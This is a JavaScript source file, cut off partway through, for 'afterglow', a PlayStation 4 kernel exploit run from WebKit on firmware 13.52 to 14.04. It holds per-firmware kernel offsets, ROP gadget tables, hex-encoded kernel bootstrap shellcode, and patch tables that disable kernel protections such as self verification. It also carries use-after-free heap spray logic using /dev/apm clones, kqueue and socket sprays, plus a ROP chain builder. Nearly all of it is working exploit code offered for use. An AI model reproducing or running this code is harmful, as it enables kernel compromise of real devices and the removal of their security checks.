/*
    afterglow -- PlayStation 4 kernel exploit for firmware 14.00
    Port to the raw13 host (WebKit entry), from the Lua original.

    Copyright (C) 2026 well0nez

    This program is free software: you can redistribute it and/or modify
    it under the terms of the GNU Affero General Public License as
    published by the Free Software Foundation, either version 3 of the
    License, or (at your option) any later version.

    This program is distributed in the hope that it will be useful,
    but WITHOUT ANY WARRANTY; without even the implied warranty of
    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
    GNU Affero General Public License for more details.

    You should have received a copy of the GNU Affero General Public License
    along with this program.  If not, see <https://www.gnu.org/licenses/>.

    Ported from the Lua original, which ran inside a game process. This
    file runs from WebKit, where the heap is groomed by someone else and the
    page can go away mid-chain -- see the handle teardown at the bottom.
    probeAfterglow() answers whether a given process can carry the exploit
    at all; it fires nothing and patches nothing.

    What the host must provide, and raw13 does:
      sc(num, ...args)      syscall, returns {lo, hi, i32}
      bufAddr(arrayBuffer)  int64 address of the backing store
      p.read1/4/8           read in this process
      p.write1/4/8          write in this process
      p.readInto(u8, at, n)
      keepAlive             array, so our buffers survive the collector
      mark(tag, detail)     log
    A way to call native code is NOT needed.
*/

import { int64 } from "./int64.js";

const S = {
  open: 5, close: 6, ioctl: 54, mprotect: 74, socket: 97, setsockopt: 105,
  getuid: 24, kqueue: 362, kevent: 363, mmap: 477, thr_self: 432,
  getpid: 20, sysctl: 202, cpuset_getaffinity: 487,
  cpuset_setaffinity: 488, dynlib_get_list: 592, dynlib_get_info: 593,
};

/* Offsets into the kernel image, one table per firmware. Everything that
   moved between 13.52 and 14.00 lives here; everything that did not is
   written once. The 13.52 column was derived from the two kernel images
   offline and cross-checked against a second method per value. */
const FIRMWARE = {
  "14.00": {
    anchor:    0x00e6c60,   /* the lock the leak hands us */
    swap_rbp:  0x0a80f68,   /* xchg rbp,rax ; ret */
    prison0:   0x111fa18,   /* holds a pointer to prison0, so read it */
    rootvnode: 0x2136e90,
    padding:   0x0b39d98,   /* start of the zero run behind kernel text */
    ghKmem:    0x0466540,
  },
  "13.52": {
    anchor:    0x00e6c60,   /* same function, same place */
    swap_rbp:  0x0a80c98,   /* 4e 95 c3, the only match in text */
    prison0:   0x111fa18,   /* same, decoded from the same instruction */
    rootvnode: 0x2136e90,
    padding:   0x0b39ad8,
    ghKmem:    0x0466290,
  },
};

/* 14.02. Every value below was measured, not carried over:

   anchor    0x00e6c30 -- the lock the leak hands back. A console reading put
             it at 0xc8aa6c30, i.e. 0x2c30 on the 16 KiB grid of the kernel
             base, which is 0x30 below 14.00's 0xe6c60. It is also the only
             value of the five that a leak can confirm by itself: the base it
             derives has to land on the 16 KiB grid.
   swap_rbp  0x0a81478 -- `4e 95 c3` (xchg rbp,rax ; ret) occurs exactly once
             in the whole 13.6 MB text image, here. 14.00's 0x0a80f68 holds
             high-entropy data on this build, so a pivot through it would load
             a stack pointer out of garbage.
   prison0   0x111fa18 -- unchanged. SYSENT and the other data symbols did not
             move either: the four data deltas measured across the two versions
             are all 0x0.
   rootvnode 0x2136e90 -- unchanged, same reason. The kernel reads this one
             through the kernel base, so a stale value is a read of unmapped
             memory and a panic.
   padding   0x0b3a4c0 -- start of the zero run behind kernel text. It is not
             14.00's 0xb39d98: on 14.02 that address holds 0x30, the middle of
             an .eh_frame entry, and the teardown stub written there would
             corrupt it. The run is 0xbe3600 - 0xb3a4c0 bytes and both ends
             cross-check against values this file already trusts -- GoldHEN's
             rvaPad 0xb3c000 sits inside it, and the RW window 0xb3c000..
             0xbe35d8 ends 0x28 before the run does. */
FIRMWARE["14.02"] = Object.assign({}, FIRMWARE["14.00"], {
  anchor:    0x00e6c30,
  swap_rbp:  0x0a81478,
  prison0:   0x111fa18,
  rootvnode: 0x2136e90,
  padding:   0x0b3a4c0,
});

/* 14.04. Kernel image structurally identical to 14.02 — same XFAST_SYSCALL,
   same SYSENT, same bootstrap shape. padding and ghKmem shifted; every other
   field unchanged. Offsets ported from sps-main, measured against decrypted
   14.04 retail image. */
FIRMWARE["14.04"] = Object.assign({}, FIRMWARE["14.02"], {
  padding:   0x0b3a298,
  ghKmem:    0x0466920,
});

/* The program header table of 14.02, read once off a live console with the
   read primitive this file already trusts. ASLR moves the base every boot;
   it does not move the segment offsets, so this table is a constant and
   re-reading it buys nothing and costs a take. A take is the scarce thing --
   the console grants two or three before the kernel faults -- so the layout
   is a table and the header read is folded into the dump chain as its first
   grab, where it costs slots instead of a shot. */
const KNOWN_LAYOUT = {
  "14.02": [
    /* Off the live program headers, not the file: ph2 va 0xd035c000 == base,
       ph4 va 0xd187c000 == base + 0x1520000. The data RVA was carried as
       0x1522000 from an older note and it is 0x2000 high -- a slice read at
       the wrong RVA is a page of somebody else's memory with no error. */
    { tag: "text", rva: 0x0000000, len: 0x0cfe9a0, flags: 5 },
    { tag: "data", rva: 0x1520000, len: 0x0606690, flags: 6 },
  ],
};

let K = null;

/* offsets into libSceLibcInternal, with the bytes that must be found there */
const GADGETS = {
  pivot:  [0x0d2812, "488b67385fc3"],   /* mov rsp,[rdi+0x38] ; pop rdi ; ret */
  rdi:    [0x0a6bae, "5fc3"],
  rsi:    [0x095560, "5ec3"],
  rdx:    [0x04e6d2, "5ac3"],
  rcx:    [0x0943ee, "59c3"],
  store:  [0x041ceb, "488907c3"],       /* mov [rdi],rax ; ret */
  load:   [0x0120b1, "488b07c3"],       /* mov rax,[rdi] ; ret */
  load8:  [0x057fae, "488b4008c3"],     /* mov rax,[rax+8] ; ret */
  add:    [0x0aaf8b, "4801f8c3"],
  sub:    [0x0275b4, "4829f8c3"],
  shr:    [0x0a9ba2, "48d3e8c3"],
  shl:    [0x0a9b98, "48d3e0c3"],
  memcpy: [0x026ad0, "554889e54889f8"],
  leave:  [0x09e59d, "c9c3"],
};

/* the read only tail of the libc text segment: executable already, claimed by
   no ELF header. An anonymous page stays non executable on this firmware
   however the mapping is widened, which is why this room is used at all. */
const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 };

const TUNE = {
  sprays: 126,   /* a hard floor, one short of it never lands */
  object: 104,   /* sprayed object, falls into the 128 byte zone */
  window: 0x4000,
  entries: 420,
  stride: 0x90,
  seed: 10,
  spare: 8,
  batch: 60,     /* setsockopt per rop entry */
  ceiling: 255,  /* how far up to look for a free unit */
};

/* any cdev will do: the exploit only needs a file whose operation table sits
   in kernel text. Deliberately not a socket -- the spray needs all 126 of
   those, and one short of that never lands in the right bucket. */
const PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];

/* The bootstrap carries its kernel addresses inside the machine code, so it
   is one blob per firmware. Between 13.52 and 14.00 exactly two of its ten
   write targets moved -- the two 0x33 -> 0x37 immediates. */
const BOOTSTRAP_TABLE = {
  "14.00":
      "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f"
    + "20c0480d000001000f22c031c0c3",
  /* 14.02. Same shape as 14.00, three differences, all forced by the image:
       - the two 0x37 immediates are at 0x1faeda/0x1faedd, not 0x1faada/
         0x1faadd. The dump differs from the post-patch image on exactly those
         two bytes: 33 -> 37, one per immediate. +0x400.
       - the `jmp [rsi]` thunk is written as a WORD. 14.00's blob encodes it as
         a dword (`c7 81 ... ff 26 48 8d`, borrowing two bytes from the next
         instruction) which would also overwrite 0xab6..0xab7. The 14.02 image
         still holds 90 90 there, so the real chain wrote two bytes, not four.
       - the byte writes are `c6 81` with the displacement spelled out; 14.00's
         short form is unchanged in meaning.
     Everything else -- the five forced branches, the 0x490 zeroing, the three
     sysent words -- is at the same RVA, because XFAST_SYSCALL (0x1c0) and
     SYSENT (0x1102b70) are the same on both versions. The blob decodes
     linearly to exactly 142 bytes and ends in ret. */
  "14.02":
      "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff0f22c0c7"
    + "81900400000000000066c781b5040000eb0066c781b9040000eb00c681c2040000eb66c7"
    + "81b40a0000ff26488d91b40a0000c781802d100102000000488991882d1001c781ac2d10"
    + "0101000000c681daae1f0037c681ddae1f00370f20c0480d000001000f22c031c0c3",
  /* 14.04. Same XFAST_SYSCALL (0x1c0) and SYSENT (0x1102b70), but the two
     0x37 immediates are at 0x1fae4a/0x1fae4d -- +0x370 from 14.00, not
     +0x400. Byte-verified in kernel-14.04.bin sha256:02a24fef: they are the
     only two 0x33 immediates three bytes apart in sys_mmap (`c6 45 9f 33` /
     `41 b2 33`, the protection clamps reached from `test ebx,0x1000`), and
     a store at 0x1faeda/0x1faedd would land on `74 0e` / `48 b8` instead.
     Everything else in the blob is unchanged. */
  "14.04":
      "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6814aae1f0037c6814dae1f00370f"
    + "20c0480d000001000f22c031c0c3",
  "13.52":
      "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
    + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
    + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
    + "488991882d1001c781ac2d100101000000c6813aa81f0037c6813da81f00370f"
    + "20c0480d000001000f22c031c0c3",
};

let BOOTSTRAP = null;

/* Pick the tables for a firmware. Returns false for one we have no kernel
   stage for -- the caller must not go on, because every address below is
   then simply wrong. */
let FW_KEY = "";

function setFirmware(fw, opts) {
  const f = FIRMWARE[fw];
  if (!f) return false;
  /* A probe opens nodes, arms a queue and sprays sockets; it never frees a
     clone and never writes a kernel address. That is the only case where a
     firmware with no patch set and no bootstrap may be selected. */
  const probeOnly = !!(opts && opts.probeOnly);
  if (!probeOnly && (!PATCH_TABLE[fw] || !BOOTSTRAP_TABLE[fw])) return false;
  /* An explicit anchor lets the constant be tested against a firmware whose
     real value is unknown: derive the base from the leak, and if it lands on
     the 16 KiB grid the anchor was right. Nothing is written either way. */
  K = (opts && typeof opts.anchor === "number" && opts.anchor > 0)
    ? Object.assign({}, f, { anchor: opts.anchor })
    : f;
  PADDING = f.padding;
  PATCHES = probeOnly ? (PATCH_TABLE[fw] || []) : PATCH_TABLE[fw];
  BOOTSTRAP = probeOnly ? (BOOTSTRAP_TABLE[fw] || null) : BOOTSTRAP_TABLE[fw];
  GH.rvaKmem = f.ghKmem;
  FW_KEY = fw;
  return true;
}

const PATCH_TABLE = {
  "14.00": [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bd79d, "eb",       "bzero"],
  [0x02bd7e1, "eb",       "pagezero"],
  [0x02bd85d, "eb",       "memcpy"],
  [0x02bd8a1, "eb",       "pagecopy"],
  [0x02bda4d, "eb",       "copyin"],
  [0x02bdefd, "eb",       "copyinstr"],
  [0x02bdfcd, "eb",       "copystr"],
  [0x01b7a43, "eb04",     "dlsym, first check"],
  [0x01b7a53, "eb04",     "dlsym, second check"],
  [0x01b7a73, "90e9",     "dlsym, nop and jump"],
  [0x01b7504, "90e9",     "load_prx"],
  [0x01b7ab8, "90e93c01", "dlsym, open it to every caller"],
  [0x0628684, "eb00",     "self verification"],
  [0x0628f6f, "eb00",     "delayed panic on suspend"],
  ],
  /* 14.02. Fourteen of these sit at the same RVA as 14.00; the last one moved
     by +0x300. Do not apply a uniform shift to the table -- the versions moved
     by five different deltas (0x0, 0x300, 0x370, 0x3f0, 0x480) and one shift
     fits at most seven of the seventeen sites. At the shifted addresses the
     image holds ordinary conditional branches (76 17, 0f 85, 74 07, 75 41),
     not patch sites, so a shifted table patches nothing real and leaves every
     real site armed.

     Every row was checked against two decrypted 14.02 kernel images, and the
     six rows inside the first 0x290000 were additionally checked against a
     pre-patch dump from a leak-only console: the byte there is the pre-patch
     one (76 17, 72 13, 75 0f, 72, 90 90, 02 48, 48 8b, 00 00, 7d c0,
     83 fe 01 75) while the post-patch image holds exactly what is written
     below. That difference is what makes this table evidence rather than a
     lookalike: 52 of 2,686,976 bytes differ across the whole span, and every
     run is a patch site, the bootstrap's 0x490 field, or an ASLR pointer. */
  "14.02": [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bd79d, "eb",       "bzero"],
  [0x02bd7e1, "eb",       "pagezero"],
  [0x02bd85d, "eb",       "memcpy"],
  [0x02bd8a1, "eb",       "pagecopy"],
  [0x02bda4d, "eb",       "copyin"],
  [0x02bdefd, "eb",       "copyinstr"],
  [0x02bdfcd, "eb",       "copystr"],
  [0x01b7a43, "eb04",     "dlsym, first check"],
  [0x01b7a53, "eb04",     "dlsym, second check"],
  [0x01b7a73, "90e9",     "dlsym, nop and jump"],
  [0x01b7504, "90e9",     "load_prx"],
  [0x01b7ab8, "90e93c01", "dlsym, open it to every caller"],
  [0x0628684, "eb00",     "self verification"],
  [0x062926f, "eb00",     "delayed panic on suspend"],
  ],
  /* 14.04. RVAs shifted from 14.02 by mixed deltas — do not apply a uniform
     shift. Every row byte-checked against kernel-14.04.bin sha256:02a24fef:
     the pre-patch byte at each RVA is the guard in the aio lane (76, 0f85,
     0f84, 0f82, 7407, 7541), so these are the live patch sites in that image.
     Do not reuse the sps-main 14.04 numbers (0x2bda9d family) — they land on
     ordinary instruction bytes here. */
  "14.04": [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bda0d, "eb",       "bzero"],
  [0x02bda51, "eb",       "pagezero"],
  [0x02bdacd, "eb",       "memcpy"],
  [0x02bdb11, "eb",       "pagecopy"],
  [0x02bdb93, "eb",       "copyin"],
  [0x02be16d, "eb",       "copyinstr"],
  [0x02be23d, "eb",       "copystr"],
  [0x01bfd35, "eb04",     "dlsym, first check"],
  [0x01bfd3f, "eb04",     "dlsym, second check"],
  [0x01bff0f, "90e9",     "dlsym, nop and jump"],
  [0x01bf76e, "90e9",     "load_prx"],
  [0x01c00da, "90e93c01", "dlsym, open it to every caller"],
  [0x0628ac4, "eb00",     "self verification"],
  [0x06293af, "eb00",     "delayed panic on suspend"],
  ],
  "13.52": [
  [0x0000acd, "eb",       "bcopy"],
  [0x02bd4ed, "eb",       "bzero"],
  [0x02bd531, "eb",       "pagezero"],
  [0x02bd5ad, "eb",       "memcpy"],
  [0x02bd5f1, "eb",       "pagecopy"],
  [0x02bd79d, "eb",       "copyin"],
  [0x02bdc4d, "eb",       "copyinstr"],
  [0x02bdd1d, "eb",       "copystr"],
  [0x01b77a3, "eb04",     "dlsym, first check"],
  [0x01b77b3, "eb04",     "dlsym, second check"],
  [0x01b77d3, "90e9",     "dlsym, nop and jump"],
  [0x01b7264, "90e9",     "load_prx"],
  [0x01b7818, "90e93c01", "dlsym, open it to every caller"],
  [0x06283c4, "eb00",     "self verification"],
  [0x0628caf, "eb00",     "delayed panic on suspend"],
  ],
};

let PATCHES = null;

/* ------------------------------------------------------------- the host */

const STATE = { ctx: null, units: {}, clones: 0, base: null, stubs: {}, batch: undefined, retry: false };

function host() {
  if (!STATE.ctx) throw new Error("afterglow: no host installed");
  return STATE.ctx;
}

/* Every line this module prints is also kept, so a run can hand its whole log
   back to the server instead of being photographed off a 1080p television at
   a resolution no one can read. */
const LOGLINES = [];
/* How many lines the server already has. A flush sends only the tail, so the
   file on disk is the whole history instead of the last snapshot. */
let LOG_SENT = 0;
let LOG_FRESH = true;
let LOG_LIVE = false;
let LOG_FAILS = 0;

/* The log goes to the disk one line at a time, synchronously. This is not a
   style choice: a kernel fault inside a read never returns to JavaScript, so
   an async fetch still in flight is lost with the page, and the console dies
   holding the only copy of where it died. A synchronous request is finished
   before the next statement runs, which is exactly the guarantee a crash log
   needs. It is only ever called outside the free-and-spray window. */
function flushLog(force) {
  if (!LOG_LIVE) return false;
  if (LOG_SENT >= LOGLINES.length && !force) return true;
  const upto = LOGLINES.length;
  try {
    /* One synchronous seed line per entry. The glycerin host exposes /api/seed
       (max 8 KiB, fsynced) and already runs; posting a block to a new
       endpoint would need a host restart, and each line is small anyway. */
    for (let i = LOG_SENT; i < upto; i++) {
      const x = new XMLHttpRequest();
      x.open("POST", "/api/seed", false);
      x.setRequestHeader("Content-Type", "text/plain;charset=utf-8");
      x.send("ag " + String(LOGLINES[i]).slice(0, 500));
    }
    LOG_SENT = upto;
    LOG_FRESH = false;
    LOG_FAILS = 0;
    return true;
  } catch (e) {
    LOG_FAILS++;
    return false;
  }
}

function say(fmt) {
  try { LOGLINES.push(String(fmt)); } catch (e) {}
  if (LOGLINES.length > 4000) {
    LOGLINES.shift();
    if (LOG_SENT > 0) LOG_SENT--;
  }
  flushLog(false);
  host().mark("AG", fmt);
}

/* Kept for the call sites that predate flushLog: same guarantee, and a forced
   flush so an empty tail still proves the page is alive. */
function postLogNow() { return flushLog(true); }

const LOW = 0x100000000;

function v(low, hi) { return new int64(low >>> 0, (hi || 0) >>> 0); }
function plus(a, n) { return n < 0 ? a.sub32(-n) : a.add32(n); }
function same(a, b) { return !!b && a.low === b.low && a.hi === b.hi; }
function inText(a) { return a.hi >= 0xffffff00 && a.low !== 0; }
function inHeap(a) { return a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.low !== 0; }
function text(a) { return "0x" + a.toString(16).padStart(16, "0"); }
function hex32(v) { return "0x" + (v >>> 0).toString(16).padStart(8, "0"); }

/* The host resolves a syscall number to a libkernel stub and only ever
   scanned for its own two dozen. Ours -- open, mprotect, kqueue, kevent,
   ioctl, the dynlib pair -- are not among them, and an unresolved number
   reaches its argument marshalling as undefined. So we scan for the rest
   ourselves, with the same shape it looks for:

       48 c7 c0 <nr32>   49 89 ca   0f 05

   One pass for everything missing, not one pass per number. */
function seedStubs() {
  const c = host();
  const need = new Set();
  for (const k in S) {
    const n = S[k];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
  }
  if (!need.size) return [];

  const base = c.libkernelBase;
  if (!base) return Array.from(need);

  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit && need.size; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (!need.has(n)) continue;
    STATE.stubs[n] = base.add32(o);
    need.delete(n);
  }
  return Array.from(need);
}

function stubFor(num) {
  const c = host();
  if (STATE.stubs[num]) return STATE.stubs[num];
  if (c.stubAddr && c.stubAddr.has(num)) return c.stubAddr.get(num);
  return null;
}

function sc(num) {
  const a = Array.prototype.slice.call(arguments, 1);
  const t = stubFor(num);
  if (!t) throw new Error("afterglow: no libkernel stub for syscall " + num);
  return host().callAddr(t, a);
}

function alloc(size) {
  const c = host();
  const ab = new ArrayBuffer(size);
  const u8 = new Uint8Array(ab);
  const dv = new DataView(ab);
  c.keepAlive.push(ab, u8, dv);
  return { ab: ab, u8: u8, dv: dv, at: c.bufAddr(ab) };
}

function rd4(at) { return host().p.read4(at) >>> 0; }
function rd8(at) { const r = host().p.read8(at); return v(r.low, r.hi); }
function wr1(at, b) { host().p.write1(at, b & 0xff); }
function wr4(at, n) { host().p.write4(at, n >>> 0); }
function wr8(at, q) { host().p.write8(at, q); }

/* p carries read1/2/4/8 and write1/2/4/8 and nothing bulk, so this walks it
   a quadword at a time and picks up the remainder by byte. */
function rdbuf(at, len) {
  const out = new Uint8Array(len);
  const pr = host().p;
  let i = 0;
  while (i + 8 <= len) {
    const q = pr.read8(plus(at, i));
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let k = 0; k < 4; k++) { out[i + k] = lo & 0xff; lo = lo >>> 8; }
    for (let k = 0; k < 4; k++) { out[i + 4 + k] = hi & 0xff; hi = hi >>> 8; }
    i += 8;
  }
  while (i < len) { out[i] = pr.read1(plus(at, i)) & 0xff; i++; }
  return out;
}

function wrbuf(at, bytes) {
  for (let i = 0; i < bytes.length; i++) wr1(plus(at, i), bytes[i]);
}

function unhex(s) {
  const out = new Uint8Array(s.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
  return out;
}

function sameBytes(a, b) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

/* 64 bit quantity into a buffer, and back */
function pokeAt(buf, off, q) {
  buf.dv.setUint32(off, q.low >>> 0, true);
  buf.dv.setUint32(off + 4, q.hi >>> 0, true);
}


function wipe(buf, len) { buf.u8.fill(0, 0, len); }

function cstr(s) {
  const b = alloc(s.length + 8);
  for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i);
  b.u8[s.length] = 0;
  return b;
}

function splitNum(n) { return v(n % LOW, Math.floor(n / LOW)); }
function asQ(x) { return (typeof x === "number") ? splitNum(x) : x; }

/* ------------------------------------------------- machine code pad */

function codeAt(pageAt, off) {
  return {
    at: plus(pageAt, off),
    n: 0,
    reset: function () { this.n = 0; return this; },
    byte: function (b) { wr1(plus(this.at, this.n), b); this.n++; return this; },
    hex: function (s) {
      const b = unhex(s);
      for (let i = 0; i < b.length; i++) this.byte(b[i]);
      return this;
    },
    dw: function (n) {
      for (let k = 0; k < 4; k++) this.byte(Math.floor(n / Math.pow(256, k)) % 256);
      return this;
    },
    qw: function (q) { return this.dw(q.low >>> 0).dw(q.hi >>> 0); },
    imm: function (bytes) {
      for (let i = 0; i < bytes.length; i++) this.byte(bytes[i]);
      return this;
    },
  };
}

/* ------------------------------------------------------- rop chain */

function makeChain(buf, gad) {
  return {
    buf: buf, base: buf.at, n: 0, fix: [], g: gad,

    slot: function (q) { pokeAt(this.buf, this.n * 8, asQ(q)); this.n++; return this.n - 1; },
    num: function (n) { return this.slot(asQ(n)); },
    hole: function () { return this.slot(v(0, 0)); },
    where: function (i) { return plus(this.base, i * 8); },
    gad: function (name) { return this.slot(this.g[name]); },
    point: function (hole, target) { this.fix.push([hole, target]); },

    seal: function () {
      for (let i = 0; i < this.fix.length; i++) {
        pokeAt(this.buf, this.fix[i][0] * 8, this.where(this.fix[i][1]));
      }
      this.gad("leave");
    },

    rdi: function (n) { this.gad("rdi"); return this.num(n); },
    rsi: function (n) { this.gad("rsi"); return this.num(n); },
    rdx: function (n) { this.gad("rdx"); return this.num(n); },

    /* rax <- *(rax + off), through the one deref gadget there is */
    follow: function (off) {
      const d = off - 8;
      if (d >= 0) { this.rdi(d); this.gad("add"); } else { this.rdi(-d); this.gad("sub"); }
      this.gad("load8");
    },

    save_rax: function (at) { this.rdi(at); this.gad("store"); },
    load_rax: function (at) { this.rdi(at); this.gad("load"); },

    /* copy len bytes from wherever rax points to dst, and report the slot
       that ends up holding the source address */
    grab: function (dst, len) {
      this.gad("rdi"); const h = this.hole();
      this.gad("store");
      this.gad("rsi"); const s = this.hole();
      this.point(h, s);
      this.rdx(len); this.rdi(dst); this.gad("memcpy");
      return s;
    },

    put: function (dst, src, len) {
      this.gad("rdi"); this.slot(dst);
      this.rsi(src); this.rdx(len); this.gad("memcpy");
    },
  };
}

/* ----------------------------------------------------------- a shot */

/* One attempt at the bug. Each takes a unit nobody used before: a unit an
   earlier attempt touched still carries a note from that attempt's queue, and
   freeing its clone again would leave a foreign queue pointing at dead
   memory. */
function shooter(gad) {
  const s = {
    g: gad, fired: 0, sprayed: 0, devs: [], queues: [],
    /* A read-only leak has no use for the "this unit was already used" note:
       the note exists so a second write does not free a clone a foreign queue
       still points at, and nothing here writes. Without this the probe's own
       twenty held clones occupy 0..19, the search skips all of them, and it
       walks up into unit numbers that were never created. */
    ignoreSpent: false,
    sockaddr: alloc(16),
  };
  const bs = [16, 2, 0x04, 0xD2, 0x0a, 0, 0, 1];
  for (let i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i];

  s.hold = function (path) {
    const fd = sc(S.open, cstr(path).at, 0).i32;
    if (fd >= 0) this.devs.push(fd);
    return fd;
  };

  /* A read-only run takes many shots and every shot primes its own clones.
     Holding all of them exhausts the descriptor table long before the last
     attempt, and a refused open reads exactly like a failed reclaim. Between
     read attempts nothing depends on them: take() primes from scratch. */
  s.drop = function () {
    /* Close kqueues FIRST - they hold pending events on the freed object.
       Then close /dev/apm clones. Order matters or the kernel panics. */
    for (let i = 0; i < this.queues.length; i++) {
      try { sc(S.close, this.queues[i]); } catch (e) {}
    }
    this.queues.length = 0;
    for (let i = 0; i < this.devs.length; i++) {
      try { sc(S.close, this.devs[i]); } catch (e) {}
    }
    this.devs.length = 0;
  };

  s.take = function (build, room) {
    /* four ways to come back empty, and telling them apart matters: one is a
       spent budget, one is a refused open, one is a kernel that would not
       arm. A bare null names none of them. */
    this.why = null;
    if (this.hold("/dev/apm") < 0) {
      this.why = "the clone node refused to open, errno " + host().errno();
      return null;
    }

    /* The ceiling used to be 15. By the second shot this process is
       already holding some fifty clones of its own, so the free numbers sit
       above that -- and a search that stops at fifteen finds nothing while
       reporting "no unused unit", which is true and useless. Look further,
       and write down why the refusals came. */
    let unit = -1, watched = -1;
    const refused = [];
    /* In a read-only leak the numbered units may not exist yet: the probe
       opened its twenty clones, then closed every /dev/apmN it found, so the
       numbering collapsed back to nothing and the search walked 63..0 through
       sixty-four ENOENTs while the exploit sat waiting. Clones are created by
       opening /dev/apm, so make some first and the numbering exists again.
       The write path keeps its old order -- this only runs for a leak. */
    if (this.ignoreSpent) {
      this.primed = 0; this.primeErr = 0;
      for (let i = 0; i < TUNE.seed; i++) {
        if (this.hold("/dev/apm") < 0) { this.primeErr = host().errno(); break; }
        this.primed++;
      }
    }
    for (let u = 0; u <= TUNE.ceiling; u++) {
      if (!this.ignoreSpent && STATE.units[u]) continue;
      const fd = this.hold("/dev/apm" + u);
      if (fd >= 0) { unit = u; watched = fd; break; }
      if (refused.length < 4) refused.push(u + ":e" + host().errno());
    }
    if (unit < 0) {
      this.why = "no apm unit among 0.." + TUNE.ceiling
                 + " (" + Object.keys(STATE.units).length + " spent, refusals "
                 + refused.join(" ") + ")";
      return null;
    }
    STATE.units[unit] = true;
    this.fired++;

    const doomed = sc(S.open, cstr("/dev/apm" + unit).at, 0).i32;
    if (doomed < 0) {
      this.why = "second open of /dev/apm" + unit + " refused, errno " + host().errno();
      return null;
    }

    const q = sc(S.kqueue).i32;
    this.queues.push(q);
    const ev = alloc(32);
    const arm = function () {
      ev.dv.setUint32(0, watched >>> 0, true);
      ev.dv.setUint32(4, 0, true);
      ev.dv.setUint16(8, 0xFFFF, true);
      ev.dv.setUint16(10, 0x0001, true);
      ev.dv.setUint32(12, 0, true);
      ev.u8.fill(0, 16, 32);
      return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    };
    const armed = arm();
    if (armed !== 0) {
      this.why = "kevent would not arm on unit " + unit + ", rv=" + armed
                 + " errno " + host().errno();
      return null;
    }

    /* Everything that is not a 128 byte allocation happens before the free.
       Anything in between lets a foreign consumer take the hole first. */
    const rop = alloc(room || 0x400);
    const frame = alloc(0x100);
    wipe(frame, 0x100);
    const c = makeChain(rop, this.g);
    c.num(0);                      /* swallowed by the pop in the pivot gadget */
    build(c);
    c.seal();
    pokeAt(frame, 0x38, rop.at);

    const body = alloc(TUNE.object);
    wipe(body, TUNE.object);
    pokeAt(body, 0x38, this.g.pivot);
    pokeAt(body, 0x58, frame.at);

    /* kept for the leak-only report. The body is what the kernel copies into
       the freed 128 byte zone, so a pointer out of it turning up in the window
       is proof that the reclaim landed rather than hope that it did. */
    this.bodyAt = body.at;
    this.frameAt = frame.at;
    this.pivotAt = this.g.pivot;

    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    req.dv.setUint32(4, 0, true);
    pokeAt(req, 8, this.sockaddr.at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);

    /* The original tapered this to TUNE.spare once sixty clones were out --
       a saving that suits a quiet game process. Here the three failures that
       reached this far all sat on a shot that had seeded eight. Seeding
       happens before the free, so it costs nothing in the window that
       decides the outcome. */
    const want = TUNE.seed;
    for (let i = 0; i < want; i++) {
      if (this.hold("/dev/apm") < 0) break;
      STATE.clones++;
    }

    const socks = [];
    for (let i = 0; i < TUNE.sprays; i++) {
      const fd = sc(S.socket, 2, 2, 0).i32;
      if (fd < 0) break;
      socks.push(fd);
    }

    /* The window: from the free to the last spray. In the Lua host each of
       these is a cheap syscall; here every one is a ROP call -- lay out a
       stack, bend a pivot cell, trip Math.expm1, put the cell back. Nothing
       may be printed inside it, so the number is only reported afterwards. */
    const hh = host();
    const stub = stubFor(S.setsockopt);
    /* One entry per batch instead of one per socket. One entry per socket
       was measured at 119 us, so 126 of them held the hole open for 15 ms;
       batched it is 0 to 1 ms, which is where the Lua host already was.
       Batches are sized to the host's rop stack (0x2000) -- twelve slots a
       call, and room for the epilogue. */
    /* How many fit in one entry is a property of the host's rop stack, not
       of this console's speed -- a slower machine wants the same answer, just
       fewer entries would help it more. The stack size is the host's own
       constant, so ask instead of assuming: build the largest batch it
       accepts, once, outside the window. */
    if (STATE.batch === undefined && hh.prepareMany && stub) {
      STATE.batch = 0;
      for (let n = TUNE.sprays; n >= 8; n = Math.floor(n * 3 / 4)) {
        try {
          const probeCalls = [];
          for (let i = 0; i < n; i++) probeCalls.push([stub, [0, 17, 128, req.at, 40]]);
          hh.prepareMany(probeCalls);
          STATE.batch = n; break;
        } catch (e) { /* too big for its stack, try smaller */ }
      }
      say("    rop stack takes " + STATE.batch + " calls per entry");
    }
    const batch = (hh.prepareMany && hh.runPrepared && stub) ? (STATE.batch || 0) : 0;
    const prepared = [];
